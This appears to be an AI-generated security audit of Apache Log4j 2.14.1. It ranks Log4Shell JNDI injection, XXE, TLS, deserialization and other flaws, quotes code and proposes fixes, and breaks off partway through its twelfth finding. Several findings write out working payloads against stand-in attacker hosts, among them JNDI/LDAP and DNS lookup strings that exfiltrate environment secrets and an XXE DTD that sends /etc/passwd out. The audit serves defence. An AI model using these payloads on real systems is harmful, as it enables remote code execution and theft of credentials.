# One-shot security audit: Apache Log4j 2.14.1 (Log4Shell)

- Model: `subq-savant-1.4` (SubQ Savant, 4M-token context)
- Method: entire codebase in ONE request — no chunking, no RAG
- Files: 1295 · Lines: 185,766
- Prompt tokens: 2,041,662 · Completion tokens: 93,918
- Latency: 1561.3s · List-price cost: $0.25

---

# Security Audit

**Scope and method.** I examined every file in the supplied listing: **1,284 file entries** (counted from the `FILE:` markers), spanning `log4j-api`, `log4j-core`, `log4j-1.2-api`, the SLF4J/JUL/JPL/JCL bridges, the web/taglib/Spring/Kubernetes/Docker/Flume/Cassandra/MongoDB/CouchDB/JDBC/JPA/NoSQL/MOM appenders and managers, the JSON-template layout module, the perf/sample modules, and the Maven wrapper. All findings below are grounded in the listed code; I have not invented files or behaviour.

**Trust boundary.** Log4j configuration is deliberately powerful: it can name classes, run scripts, and resolve lookups. I do not report every configuration-driven class load as a vulnerability. I report where attacker-controlled data reaches a dangerous sink, where an intended security control is bypassed, or where a credential/secret handling path is unsafe. Where a finding depends on a deployment precondition, I state it.

---

## Findings (ranked)

### 1. **Critical** — Remote JNDI injection through runtime lookup substitution (Log4Shell class)

**Location.**
- Sink: `log4j-core/src/main/java/org/apache/logging/log4j/core/lookup/JndiLookup.java:49-61` and `:70-75`
- Sink: `log4j-core/src/main/java/org/apache/logging/log4j/core/net/JndiManager.java:171-173` (context creation `:175-186`)
- Entry point: `log4j-core/src/main/java/org/apache/logging/log4j/core/pattern/MessagePatternConverter.java:127-135` and `:148-151`
- Default flag: `log4j-core/src/main/java/org/apache/logging/log4j/core/util/Constants.java:63-64`
- Resolution: `log4j-core/src/main/java/org/apache/logging/log4j/core/lookup/StrSubstitutor.java:1033-1047` and `:1104-1111`
- Registry: `log4j-core/src/main/java/org/apache/logging/log4j/core/lookup/Interpolator.java:109-115` and `:206-233`

**Full exploit chain.**
1. An application logs an attacker-controlled string, e.g. `logger.info("{}", userInput)`, with `userInput = "${jndi:ldap://attacker.example/a}"`. `MessagePatternConverter.format` writes the message into the working buffer and then, because lookups are enabled by default, scans for `${` and calls the substitutor:
   ```java
   127:            if (config != null && !noLookups) {
   128:                for (int i = offset; i < workingBuilder.length() - 1; i++) {
   129:                    if (workingBuilder.charAt(i) == '$' && workingBuilder.charAt(i + 1) == '{') {
   130:                        final String value = workingBuilder.substring(offset, workingBuilder.length());
   131:                        workingBuilder.setLength(offset);
   132:                        workingBuilder.append(config.getStrSubstitutor().replace(event, value));
   133:                    }
   134:                }
   135:            }
   ```
   `noLookups` is false by default: `this.noLookups = Constants.FORMAT_MESSAGES_PATTERN_DISABLE_LOOKUPS || noLookupsIdx >= 0;` (`:60`), and `FORMAT_MESSAGES_PATTERN_DISABLE_LOOKUPS` reads `log4j2.formatMsgNoLookups` with default `false` (`Constants.java:63-64`).
2. `StrSubstitutor.substitute` matches `${jndi:ldap://attacker.example/a}` and calls `resolveVariable`:
   ```java
   1104:    protected String resolveVariable(final LogEvent event, final String variableName, final StringBuilder buf,
   1105:                                     final int startPos, final int endPos) {
   1106:        final StrLookup resolver = getVariableResolver();
   1107:        if (resolver == null) {
   1108:            return null;
   1109:        }
   1110:        return resolver.lookup(event, variableName);
   1111:    }
   ```
3. `Interpolator.lookup` splits the prefix `jndi`, retrieves the registered `JndiLookup`, and invokes it:
   ```java
   111:            strLookupMap.put(LOOKUP_KEY_JNDI,
   112:                Loader.newCheckedInstanceOf("org.apache.logging.log4j.core.lookup.JndiLookup", StrLookup.class));
   ...
   220:            if (lookup != null) {
   221:                value = event == null ? lookup.lookup(name) : lookup.lookup(event, name);
   222:            }
   ```
4. `JndiLookup.lookup` keeps the URL unchanged because it contains `:`:
   ```java
   54:        final String jndiName = convertJndiName(key);
   55:        try (final JndiManager jndiManager = JndiManager.getDefaultManager()) {
   56:            return Objects.toString(jndiManager.lookup(jndiName), null);
   ...
   70:    private String convertJndiName(final String jndiName) {
   71:        if (!jndiName.startsWith(CONTAINER_JNDI_RESOURCE_PATH_PREFIX) && jndiName.indexOf(':') == -1) {
   72:            return CONTAINER_JNDI_RESOURCE_PATH_PREFIX + jndiName;
   73:        }
   74:        return jndiName;
   75:    }
   ```
5. `JndiManager.lookup` delegates to the JNDI `InitialContext`:
   ```java
   171:    public <T> T lookup(final String name) throws NamingException {
   172:        return (T) this.context.lookup(name);
   173:    }
   ```
   The context was created with `new InitialContext(data)` (`:180`). For `ldap://`, `rmi://`, `dns://`, `iiop://`, etc., the JNDI URL context provider connects to the attacker-controlled server. The returned object can be deserialized, or a remote `Reference` codebase can be loaded on vulnerable JDKs. Even where remote class loading is disabled, a `dns:` URL gives a blind exfiltration channel.

**A second, nested-data chain.** Because `StrSubstitutor` recursively substitutes the replacement value (`:1040-1047`), an attacker can log:
`${jndi:dns://${env:AWS_SECRET_ACCESS_KEY}.attacker.example}`
The nested `${env:...}` is resolved first (finding 2), the resulting secret is placed in the DNS name, and `JndiLookup` performs the DNS lookup. This exfiltrates secrets even without code execution.

**Why existing checks do not stop it.**
- `noLookups` is only a pattern option or an opt-in system property, and its default is `false` (`Constants.java:63-64`).
- `convertJndiName` (`JndiLookup.java:70-75`) only prefixes names that have no colon; it does not reject `ldap:`, `rmi:`, `dns:`, or any other remote scheme.
- `Interpolator` registers JNDI unconditionally when `log4j-core` is present (`Interpolator.java:109-115`).
- `JndiManager` uses an unrestricted `InitialContext` and applies no `ObjectInputFilter` and no `trustURLCodebase` restrictions (`JndiManager.java:171-186`).
- There is no recursion-depth or scheme restriction in `StrSubstitutor`.

**Other runtime sinks for the same primitive** (each is a cross-file hop into `StrSubstitutor`): `RoutingAppender.java:226-228` (`configuration.getStrSubstitutor().replace(event, pattern)`), `PatternProcessor.java:290` (rolling-file name), `HttpURLConnectionManager.java:95` (HTTP header), `KafkaManager.java:112-114` (Kafka key), `AsyncLogger.java:499-503` (logger properties). Any configuration that puts `${ctx:key}` in one of these values lets an attacker-controlled MDC entry become a JNDI URL. `PatternProcessor.formatFileName` also writes the substituted value back into the file name buffer (`:290-292`), so an attacker-controlled MDC value can traverse paths if the file pattern uses it.

**Concrete fix.**
- Remove lookup evaluation from message content (`MessagePatternConverter.java:127-135`, `:148-151`) or make `log4j2.formatMsgNoLookups` default to `true`.
- In `JndiLookup`, allow only `java:` names from an explicit local allowlist and reject every remote scheme.
- Remove `JndiLookup` from `Interpolator`'s default registry, or expose it only to configuration-time lookups, not event-time lookups.
- Set `com.sun.jndi.ldap.object.trustURLCodebase=false`, `com.sun.jndi.rmi.object.trustURLCodebase=false`, and `com.sun.jndi.cosnaming.object.trustURLCodebase=false`.
- Apply a JEP 290 `ObjectInputFilter` to any JNDI deserialization and use a restricted `InitialContext` environment.
- Bound recursive substitution and never recursively substitute values obtained from the event context into a lookup name.

---

### 2. **High** — Secret and environment disclosure through message lookups

**Location.**
- Entry point: `MessagePatternConverter.java:127-135` and `:148-151`
- Registry: `Interpolator.java:100-107` (`sys`, `env`, `main`, `marker`, `java`) and `:126` (`ctx`), `:117-124` (`jvmrunargs`)
- Individual lookups: `EnvironmentLookup.java:34-37`, `SystemPropertiesLookup.java:41-49`, `ContextMapLookup.java:56-59`, `JmxRuntimeInputArgumentsLookup.java:32-37`, `WebLookup.java:33-114` (attributes/init params at `:40-48`, `:104-110`)

**Full exploit chain.**
1. Attacker logs `${env:DB_PASSWORD}` (or `${sys:user.home}`, `${ctx:sessionToken}`, `${jvmrunargs:0}`, `${web:attr.secret}`).
2. `MessagePatternConverter` calls `config.getStrSubstitutor().replace(event, value)` (`:132`).
3. `StrSubstitutor.resolveVariable` asks `Interpolator.lookup` (`StrSubstitutor.java:1110`, `Interpolator.java:206-222`).
4. `Interpolator` dispatches `env` to `EnvironmentLookup`, whose `lookup` is simply:
   ```java
   35:    public String lookup(final LogEvent event, final String key) {
   36:        return System.getenv(key);
   37:    }
   ```
   `sys` returns `System.getProperty(key)` (`SystemPropertiesLookup.java:42-44`); `ctx` returns `event.getContextData().getValue(key)` (`ContextMapLookup.java:57-58`); `jvmrunargs` exposes the JVM input argument map (`JmxRuntimeInputArgumentsLookup.java:32-37`); `web` returns servlet context attributes and init parameters (`WebLookup.java:40-48`, `:104-110`).
5. The value is appended to the log event, written to disk/console/network.

**Why existing checks do not stop it.** There is no check at all on these lookups in message content. The only switch is the same default-false `noLookups` flag and the `nolookups` pattern option (`MessagePatternConverter.java:59-60`, `:64-74`). Even if the JNDI finding is fixed, `env`, `sys`, `ctx`, `jvmrunargs`, and `web` remain reachable.

**Concrete fix.** Disable lookups in message content by default. If substitutions are required, use a narrow allowlist of side-effect-free lookups (for example date formatting) and never expose `env`, `sys`, `ctx`, `jvmrunargs`, or `web` to event-time substitution. Redact known-sensitive keys in any output path.

---

### 3. **High** — XXE in the Log4j 1.x XML configuration parser

**Location.**
- `log4j-1.2-api/src/main/java/org/apache/log4j/xml/XmlConfiguration.java:126-143` (InputSource with system ID) and `:145-175` (parser setup)
- `log4j-1.2-api/src/main/java/org/apache/log4j/xml/Log4jEntityResolver.java:37-50`

**Full exploit chain.**
1. An attacker causes an XML configuration to be parsed. Entry points include `log4j.configuration` pointing at an attacker URL (opened by `log4j-core/.../config/ConfigurationSource.java:312-343`), direct use of the class, or a management interface that feeds XML.
2. `XmlConfiguration.doConfigure()` creates the input:
   ```java
   132:                InputSource inputSource = new InputSource(source.getInputStream());
   133:                inputSource.setSystemId("dummy://log4j.dtd");
   134:                return parser.parse(inputSource);
   ```
3. The parser is created with DTD validation enabled and no external-entity restrictions:
   ```java
   159:            dbf.setValidating(true);
   160:
   161:            DocumentBuilder docBuilder = dbf.newDocumentBuilder();
   162:
   163:            docBuilder.setErrorHandler(new SAXErrorHandler());
   164:            docBuilder.setEntityResolver(new Log4jEntityResolver());
   165:
   166:            Document doc = action.parse(docBuilder);
   ```
4. `Log4jEntityResolver` only intercepts the benign DTD and otherwise returns `null`, which tells the parser to use its default resolution:
   ```java
   39:        if (systemId.endsWith("log4j.dtd") || PUBLIC_ID.equals(publicId)) {
   ...
   49:        return null;
   ```
5. With `<!DOCTYPE log4j:configuration SYSTEM "http://attacker/evil.dtd">` and an external DTD containing `<!ENTITY % file SYSTEM "file:///etc/passwd"> <!ENTITY % exfil SYSTEM "http://attacker/?d=%file;"> %exfil;`, the parser reads a local file and sends it to the attacker. A simpler `<!ENTITY xxe SYSTEM "file:///etc/passwd">` used in an attribute also expands.

**Why existing checks do not stop it.** The custom `EntityResolver` is an allowlist for the bundled `log4j.dtd`, but returning `null` for every other ID delegates to the default resolver. None of `disallow-doctype-decl`, `external-general-entities=false`, `external-parameter-entities=false`, or `load-external-dtd=false` is set, and `setValidating(true)` actively requires DTD processing. `setExpandEntityReferences` is left at its default `true`.

**Concrete fix.** Mirror the hardened parser in `log4j-core`'s `XmlConfiguration`:
```java
factory.setValidating(false);
factory.setExpandEntityReferences(false);
factory.setFeature("http://apache.org/xml/features/disallow-doctype-decl", true);
factory.setFeature("http://xml.org/sax/features/external-general-entities", false);
factory.setFeature("http://xml.org/sax/features/external-parameter-entities", false);
factory.setFeature("http://apache.org/xml/features/nonvalidating/load-external-dtd", false);
factory.setAttribute(XMLConstants.ACCESS_EXTERNAL_DTD, "");
factory.setAttribute(XMLConstants.ACCESS_EXTERNAL_SCHEMA, "");
factory.setXIncludeAware(false);
```
If DTD validation is required, validate against a local schema instead, and have the entity resolver return an empty `InputSource` for unknown IDs rather than `null`.

*Related residual risk:* `log4j-core`'s `config/xml/XmlConfiguration.java` correctly disables DTD/external entities (`:194-200`), but still enables XInclude (`:216-247`). If untrusted XML configuration is parsed there, `xi:include` can cause SSRF or local-file inclusion. I did not rank it separately because configuration input is already code-capable, but it should be disabled for untrusted configurations.

---

### 4. **Medium** — TLS host name verification is disabled by default, and SSL configuration fails open

**Location.**
- `log4j-core/src/main/java/org/apache/logging/log4j/core/net/ssl/SslConfigurationFactory.java:45-86`, especially `:82` (default `false`)
- `log4j-core/src/main/java/org/apache/logging/log4j/core/net/UrlConnectionFactory.java:46-77`, especially `:70-75`
- `log4j-core/src/main/java/org/apache/logging/log4j/core/config/ConfigurationSource.java:360-390`, especially `:365-371`
- `log4j-core/src/main/java/org/apache/logging/log4j/core/net/ssl/LaxHostnameVerifier.java:25-37` (`verify` always returns `true`)
- `log4j-core/src/main/java/org/apache/logging/log4j/core/net/SmtpManager.java:344-350`
- `log4j-core/src/main/java/org/apache/logging/log4j/core/net/SslSocketManager.java:137-143` and `:184-198`
- `log4j-core/src/main/java/org/apache/logging/log4j/core/net/ssl/SslConfiguration.java:81-123` (fail-open) and `:231-239` (plugin factory hardcodes `false`)

**Full exploit chain.**
1. An application configures a trust store (for an internal CA) through `log4j2.trustStoreLocation`, or configures an SMTP/Syslog TLS appender.
2. `SslConfigurationFactory` reads `log4j2.sslVerifyHostName` with default `false`:
   ```java
   82:            boolean isVerifyHostName = props.getBooleanProperty(verifyHostName, false);
   83:            sslConfiguration = SslConfiguration.createSSLConfiguration("https", keyStoreConfiguration,
   84:                trustStoreConfiguration, isVerifyHostName);
   ```
3. For HTTPS configuration download or watching, `UrlConnectionFactory` installs the lax verifier:
   ```java
   70:        if (url.getProtocol().equals(HTTPS) && sslConfiguration != null) {
   71:            ((HttpsURLConnection) urlConnection).setSSLSocketFactory(sslConfiguration.getSslSocketFactory());
   72:            if (!sslConfiguration.isVerifyHostName()) {
   73:                ((HttpsURLConnection) urlConnection).setHostnameVerifier(LaxHostnameVerifier.INSTANCE);
   74:            }
   75:        }
   ```
   `ConfigurationSource.java:365-371` does the same for configuration sources.
4. `LaxHostnameVerifier.verify` returns `true` unconditionally (`LaxHostnameVerifier.java:34-37`). A network attacker with any certificate signed by a trusted CA (or a mis-issued certificate) can impersonate the server and read or modify configuration traffic and log data.
5. For SMTP over TLS, `SmtpManager` sets `mail.smtps.ssl.checkserveridentity` to `isVerifyHostName()` (`:349`), which is false by default; for raw `SSLSocket` syslog, `SslSocketManager.createSocket` (`:137-143`) never sets an endpoint identification algorithm, so host name verification is absent even if the flag were true.
6. `SslConfiguration.createSslContext` also fails open: if the configured trust store cannot be loaded, it falls back to the JVM default trust managers (`:88-95`, `:97-109`), silently widening trust instead of failing closed.
7. The `@PluginFactory` 3-argument `createSSLConfiguration` hardcodes `false`:
   ```java
   238:        return new SslConfiguration(protocol, keyStoreConfig, trustStoreConfig, false);
   ```
   The overload that accepts `verifyHostName` (`:251-259`) is not annotated as a plugin factory, so normal plugin configuration cannot set it to true.

**Why existing checks do not stop it.** The trust store validates the certificate chain, but host name verification is a separate check. It is disabled by default, the lax verifier accepts everything, and the raw SSL socket path has no endpoint identification at all. The fail-open fallback can also replace a broken custom trust store with the default one.

**Concrete fix.**
- Default `log4j2.sslVerifyHostName` to `true`.
- Make the plugin factory accept `verifyHostName` with `defaultBoolean = true`, and remove the hardcoded `false`.
- Delete `LaxHostnameVerifier` usage, or require an explicit, documented opt-in.
- For `SSLSocket`, set `SSLParameters.setEndpointIdentificationAlgorithm("HTTPS")` before connecting.
- Fail closed when a configured key/trust store cannot be loaded; never silently fall back to the default trust manager.
- For SMTP, always set `mail.smtps.ssl.checkserveridentity=true` unless explicitly overridden.

---

### 5. **Medium** (latent) — Nested deserialization bypass in `LogEventProxy` via `MarshalledObject`

**Location.**
- `log4j-core/src/main/java/org/apache/logging/log4j/core/impl/Log4jLogEvent.java:992-1004` (marshalling/write) and `:1019-1027` (`message()` calls `get()`)
- `log4j-api/src/main/java/org/apache/logging/log4j/util/FilteredObjectInputStream.java:38-46` (allows `java.rmi.MarshalledObject`) and `:84-91` (allowlist only on the outer stream)
- `log4j-core/src/main/java/org/apache/logging/log4j/core/layout/SerializedLayout.java:30-35` (deprecated security warning) and `:64-74` (writes `LogEvent` objects)

**Full exploit chain.**
1. An application deserializes a Log4j event from an untrusted source using `FilteredObjectInputStream` (the class is explicitly designed for deserializing Log4j objects) or calls the public `Log4jLogEvent.deserialize` (`Log4jLogEvent.java:766`).
2. The outer stream contains a `Log4jLogEvent$LogEventProxy`. `FilteredObjectInputStream.resolveClass` permits `java.rmi.MarshalledObject` because it is in `REQUIRED_JAVA_CLASSES`:
   ```java
   42:            // for Message delegate
   43:            "java.rmi.MarshalledObject",
   ```
3. `LogEventProxy.readResolve` (`:1010-1017`) calls `message()`:
   ```java
   1019:        private Message message() {
   1020:            if (marshalledMessage != null) {
   1021:                try {
   1022:                    return marshalledMessage.get();
   ```
4. `MarshalledObject.get()` deserializes its embedded byte array using its own internal `ObjectInputStream`, **not** the caller's `FilteredObjectInputStream`. The allowlist is never applied to that nested stream.
5. The attacker embeds any gadget class in the marshalled payload. It is instantiated during `get()` before the `messageString` fallback, giving a deserialization gadget chain and potentially RCE.

**Why existing checks do not stop it.** The allowlist checks only classes in the outer stream. `MarshalledObject` is explicitly allowed, and its contents are opaque bytes to the outer filter. The `messageString` fallback (`:1027`) is only used after `get()` fails, which is too late. The default allowlist is also broad: `java.util.` and `org.apache.logging.log4j.` (`FilteredObjectInputStream.java:48-56`) admit many classes.

**Precondition.** The listing contains no socket receiver that deserializes events, so this is latent unless an application uses `Log4jLogEvent.deserialize`/`FilteredObjectInputStream` on untrusted data. That is a realistic use of the public API.

**Concrete fix.** Remove `MarshalledObject` from the allowlist and from `LogEventProxy`; serialize the message through the same filtered stream, or require an explicit `Message` allowlist. If marshalling must remain, apply a JEP 290 `ObjectInputFilter` to the nested stream, or reject marshalled content entirely. Consider removing `SerializedLayout` and `LogEventProxy` deserialization.

---

### 6. **Medium** — JMX reconfiguration MBean allows arbitrary file/URL reads and configuration-driven code execution

**Location.**
- `log4j-core/src/main/java/org/apache/logging/log4j/core/jmx/LoggerContextAdmin.java:118-138` (`setConfigLocationUri`) and `:192-208` (`setConfigText`)
- Registration: `log4j-core/src/main/java/org/apache/logging/log4j/core/jmx/Server.java:130-132`, `:134-188`; invoked from `LoggerContext.java:637-642`
- Configuration sinks: `log4j-core/src/main/java/org/apache/logging/log4j/core/config/xml/XmlConfiguration.java:284-310` and `:369-432`; `log4j-core/src/main/java/org/apache/logging/log4j/core/script/ScriptManager.java:120-140` and `:168-175`; `log4j-1.2-api/src/main/java/org/apache/log4j/config/PropertiesConfiguration.java:441-469` and `:585-594`

**Full exploit chain.**
1. A client with access to the platform MBean server (a local process, or a remote JMX client if a connector is exposed) invokes `LoggerContextAdminMBean.setConfigLocationUri("http://attacker/config.xml")` or `setConfigText("<Configuration>...</Configuration>", "UTF-8")`.
2. `LoggerContextAdmin` opens the location or wraps the text:
   ```java
   129:            configSource = new ConfigurationSource(new FileInputStream(configFile), configFile);
   130:        } else {
   131:            final URL configURL = new URL(configLocation);
   ...
   133:            configSource = new ConfigurationSource(configURL.openStream(), configURL);
   134:        }
   135:        final Configuration config = ConfigurationFactory.getInstance().getConfiguration(loggerContext, configSource);
   136:        loggerContext.start(config);
   ```
   ```java
   198:            final InputStream in = new ByteArrayInputStream(configText.getBytes(charsetName));
   199:            final ConfigurationSource source = new ConfigurationSource(in);
   200:            final Configuration updated = ConfigurationFactory.getInstance().getConfiguration(loggerContext, source);
   201:            loggerContext.start(updated);
   ```
3. The configuration is parsed by the normal factories. XML configuration can instantiate plugins (`XmlConfiguration.parseElement` at `:284-310` uses `OptionConverter.instantiateByClassName` at `:287-288`), execute `<Script>` elements via `ScriptManager`, and resolve JNDI lookups (finding 1). A properties configuration through the 1.2 bridge can instantiate arbitrary appender/layout classes (`PropertiesConfiguration.java:443`, `:484`, `:587`).
4. The result is code execution in the logging process, or at minimum arbitrary file read/SSRF through the supplied URL.

**Why existing checks do not stop it.** `Server` registers these MBeans by default unless `log4j2.disable.jmx=true` (`Server.java:130-132`). The MBean methods perform no authentication, authorization, or source validation of their own; JMX access control is entirely external and frequently absent. `setConfigLocationUri` only rejects empty locations (`LoggerContextAdmin.java:120-122`).

**Concrete fix.** Do not expose configuration text or arbitrary configuration URLs through remotely accessible MBeans. If reconfiguration must be supported, require an authenticated, local-only JMX connector and an explicit permission check; restrict URLs to a configured allowlist; validate against a schema; and disable scripts, JNDI lookups, and arbitrary plugin class loading for remote updates.

---

### 7. **Medium** — Log4j 1 compatibility appender bypasses threshold and mishandles filter chains

**Location.**
- `log4j-1.2-api/src/main/java/org/apache/log4j/AppenderSkeleton.java:105-107` (`isAsSevereAsThreshold`), `:113-116` (`doAppend`)
- `log4j-1.2-api/src/main/java/org/apache/log4j/AppenderSkeleton.java:37-39`, `:57-64` (filter storage)
- `log4j-1.2-api/src/main/java/org/apache/log4j/bridge/AppenderAdapter.java:43-60` (only the head filter is bridged)
- `log4j-1.2-api/src/main/java/org/apache/log4j/bridge/FilterAdapter.java:41-55` (filter loop)

**Full exploit chain.**
1. An administrator configures a Log4j 1 appender with `Threshold=ERROR` or with a chain of filters, expecting events below the threshold or denied by a filter to be suppressed.
2. The bridge converts only the head filter: `AppenderAdapter.java:45-58` reads `appender.getFilter()` and builds a Log4j 2 filter; the threshold is not read at all.
3. When an event arrives, `Adapter.append` calls the legacy appender:
   ```java
   73:        @Override
   74:        public void append(LogEvent event) {
   75:            appender.doAppend(new LogEventAdapter(event));
   76:        }
   ```
4. `AppenderSkeleton.doAppend` ignores both the threshold and the filter chain:
   ```java
   113:    @Override
   114:    public void doAppend(final LoggingEvent event) {
   115:        append(event);
   116:    }
   ```
   `isAsSevereAsThreshold` (`:105-107`) and `headFilter` (`:37-39`) are never consulted. `WriterAppender.append` only checks `closed`, the writer, and the layout (`WriterAppender.java:155-158`, `:169-185`), not threshold or filters.
5. Events that should be denied are written to the destination. Conversely, a multi-filter chain can hang: `FilterAdapter.filter` always calls `filter.decide(...)` and resets `next = filter.getNext()`:
   ```java
   43:        Filter next = filter;
   44:        while (next != null) {
   45:            switch (filter.decide(loggingEvent)) {
   ...
   52:            next = filter.getNext();
   53:        }
   ```
   If the head filter returns `NEUTRAL` and has a next filter, `next` is non-null forever and the logging thread loops indefinitely (a denial of service).

**Why existing checks do not stop it.** The legacy threshold and filter fields exist but are not invoked by `doAppend`; the bridge handles only the head filter; and the bridge's own filter loop uses the head filter rather than the current `next` element.

**Concrete fix.** Implement the full Log4j 1 `doAppend` contract in `AppenderSkeleton`: reject if `closed`, reject if `!isAsSevereAsThreshold(event.getLevel())`, walk the filter chain with `decide` and stop on `DENY`/`ACCEPT`, then call `append`. Fix `FilterAdapter` to call `next.decide(...)` and advance `next = next.getNext()`. Also propagate the legacy threshold into the Log4j 2 adapter.

---

### 8. **Medium** — Maven wrapper downloads and executes a jar without integrity verification

**Location.** `.mvn/wrapper/MavenWrapperDownloader.java:34-41` (paths), `:55-63` (reads `wrapperUrl`), `:76` (logs URL), `:108-114` (opens URL and writes the jar)

**Full exploit chain.**
1. An attacker can modify `.mvn/wrapper/maven-wrapper.properties` in a repository (for example, through a pull request or a compromised dependency). The downloader reads:
   ```java
   55:        File mavenWrapperPropertyFile = new File(baseDirectory, MAVEN_WRAPPER_PROPERTIES_PATH);
   56:        String url = DEFAULT_DOWNLOAD_URL;
   57:        if(mavenWrapperPropertyFile.exists()) {
   ...
   62:                mavenWrapperProperties.load(mavenWrapperPropertyFileInputStream);
   63:                url = mavenWrapperProperties.getProperty(PROPERTY_NAME_WRAPPER_URL, url);
   ```
2. A developer or CI job runs `./mvnw`. The downloader fetches the URL and writes `.mvn/wrapper/maven-wrapper.jar`:
   ```java
   108:        URL website = new URL(urlString);
   109:        ReadableByteChannel rbc;
   110:        rbc = Channels.newChannel(website.openStream());
   111:        FileOutputStream fos = new FileOutputStream(destination);
   112:        fos.getChannel().transferFrom(rbc, 0, Long.MAX_VALUE);
   ```
3. The Maven wrapper script (outside this listing) executes that jar as part of the build, giving code execution on the developer/CI machine.

**Why existing checks do not stop it.** There is no checksum, signature, or protocol restriction. The URL may even be `http:` or `file:`. The default URL is HTTPS, but it is overridable by a repository file.

**Concrete fix.** Remove the downloader or pin the URL and verify a SHA-256 checksum before writing the jar; require HTTPS; never execute a downloaded jar. Prefer the official wrapper distribution with published checksums.

---

### 9. **Low** — Sensitive values leak into logs through manager names and configuration `toString` methods

**Location.**
- `log4j-core/src/main/java/org/apache/logging/log4j/core/appender/mom/kafka/KafkaManager.java:143-149`; logged at `log4j-core/src/main/java/org/apache/logging/log4j/core/appender/AbstractManager.java:64-68`
- `log4j-core/src/main/java/org/apache/logging/log4j/core/appender/mom/JmsAppender.java:103-104`; `JmsManager.java:113-119`; logged at `JmsManager.java:128-131` and `:176`, `:186`; JNDI credentials stored at `JndiManager.java:142-145`
- `log4j-mongodb4/src/main/java/org/apache/logging/log4j/mongodb4/MongoDb4Provider.java:95-117` and `:124-130`; manager name at `log4j-core/.../appender/nosql/NoSqlAppender.java:73-77`; logged at `AbstractManager.java:64-68`

**Full exploit chain.**
1. Configuration contains a secret: a Kafka `sasl.jaas.config` or `ssl.keystore.password`, a JMS JNDI `securityCredentials`, or a MongoDB connection string with `user:password@host`.
2. `KafkaManager.getManager` concatenates every property value into the manager name (`:145-149`); `JmsManagerConfiguration.toString` includes `jndiProperties`; `MongoDb4Provider.toString` includes the connection string.
3. `AbstractManager` logs the name at debug (`:67`), and JMS logs the configuration on errors/reconnects. The secret is persisted in log files.

**Why existing checks do not stop it.** `SmtpManager` demonstrates the correct pattern by hashing the password into its name (`SmtpManager.java:110-146`), but these paths do not. `JmsAppender.Builder.toString` excludes the JMS password but includes `securityCredentials` (`JmsAppender.java:212`).

**Concrete fix.** Never put property values into manager names; use a hash of the name plus properties. Redact `SECURITY_CREDENTIALS`, Kafka SASL/SSL properties, and Mongo connection strings in every `toString`. Mark secrets `sensitive=true` and ensure the plugin visitor's debug output hashes them.

---

### 10. **Low** — XML injection in `MapMessage` and `StructuredDataMessage` XML output

**Location.**
- `log4j-api/src/main/java/org/apache/logging/log4j/message/MapMessage.java:353-365` (key appended raw at `:357`, value escaped at `:361`)
- `log4j-api/src/main/java/org/apache/logging/log4j/message/StructuredDataMessage.java:358-364` (type and id appended raw at `:360-361`)

**Full exploit chain.**
1. An application logs a `MapMessage`/`StringMapMessage` whose key comes from user input, or a `StructuredDataMessage` whose type/id comes from user input.
2. A layout or pattern formats it as XML, e.g. `%m{XML}` or `MapMessage.asString("XML")`.
3. `MapMessage.asXml` writes:
   ```java
   356:            sb.append("  <Entry key=\"")
   357:                    .append(data.getKeyAt(i))
   358:                    .append("\">");
   ```
   A key such as `x"><injected attr="y` breaks out of the attribute. `StructuredDataMessage.asXml` similarly writes `<type>value</type>` and `<id>value</id>` without escaping.
4. A downstream XML parser or log viewer sees injected elements or attributes. If that parser has DTD/entity processing enabled, the injected XML can become an XXE/deserialization entry point; otherwise it causes log forging and data confusion.

**Why existing checks do not stop it.** `StringBuilders.escapeXml` is applied only to the value in `MapMessage.asXml` (`:361`), and not at all to `type`/`id` in `StructuredDataMessage.asXml`.

**Concrete fix.** Escape keys, type, and id with `StringBuilders.escapeXml` (or use a proper XML writer) before appending. Validate structured data IDs against the RFC 5424 allowed character set.

---

### 11. **Low** — Deserialization denial of service in `SortedArrayStringMap`

**Location.** `log4j-api/src/main/java/org/apache/logging/log4j/util/SortedArrayStringMap.java:589-631`, especially `:601-614`; allocation at `:368-372`

**Full exploit chain.**
1. An attacker supplies a serialized `SortedArrayStringMap` to an application that deserializes with `FilteredObjectInputStream`. The class is allowed by the `org.apache.logging.log4j.` prefix (`FilteredObjectInputStream.java:48-56`).
2. `readObject` reads an unbounded capacity and mapping count:
   ```java
   601:        final int capacity = s.readInt();
   602:        if (capacity < 0) {
   603:            throw new InvalidObjectException("Illegal capacity: " + capacity);
   604:        }
   ...
   607:        final int mappings = s.readInt();
   608:        if (mappings < 0) {
   609:            throw new InvalidObjectException("Illegal mappings count: " + mappings);
   610:        }
   ...
   613:        if (mappings > 0) {
   614:            inflateTable(capacity);
   ```
   `inflateTable` allocates `new String[capacity]` and `new Object[capacity]` (`:370-371`). A capacity near `Integer.MAX_VALUE` causes `OutOfMemoryError`; `mappings > capacity` causes `ArrayIndexOutOfBoundsException` during the loop at `:620-629`.
3. The outer `FilteredObjectInputStream` does not limit array sizes; the Java 9 `DefaultObjectInputFilter` only checks class names (`log4j-api-java9/.../DefaultObjectInputFilter.java:62-86`).

**Why existing checks do not stop it.** Only negative capacity/count are rejected. There is no upper bound and no relationship check between `mappings` and `capacity`.

**Concrete fix.** Cap capacity to a small maximum (for example, 1024), require `mappings <= capacity`, and apply a JEP 290 filter with an array-length limit. Reject malformed input with `InvalidObjectException` rather than allowing an `Error` to escape.

---

### 12. **Low** — Log file creation follows symlinks, with a TOCTOU on POSIX attribute changes

**Location.**
- `log4j-core/src/main/java/org/apache/logging/log4j/core/appender/FileManager.java:187-204` (`new FileOutputStream(file, isAppend)` at `:192`; `defineAttributeView(Paths.get(filename))` at `:202`) and `:209-220` (attribute changes on the path)
- `log4j-core/src/main/java/org/apache/logging/log4j/core/appender/RandomAccessFileManager.java:188-211` (`new RandomAccessFile(name, "rw")` at `:199`)
- `log4j-core/src/main/java/org/apache/logging/log4j/core/appender/MemoryMappedFileManager.java:331-352` (`new RandomAccessFile(name, "rw")` at `:342`)
- Sink for attributes: `log4j-core/src/main/java/org/apache/logging/log4j/core/util/FileUtils.java:150-180` (`Files.getFileAttributeView(path, ...)` at `:154`)

**Full exploit chain.**
1. A service running with elevated privileges logs to a path inside an attacker-writable directory (for example `/tmp`, a shared volume, or a drop folder).
2. A local attacker replaces the log file with a symlink to a sensitive file before the appender opens it. `FileOutputStream`/`RandomAccessFile` follow the link, so log data is written to, or the target is truncated by, the sensitive file.
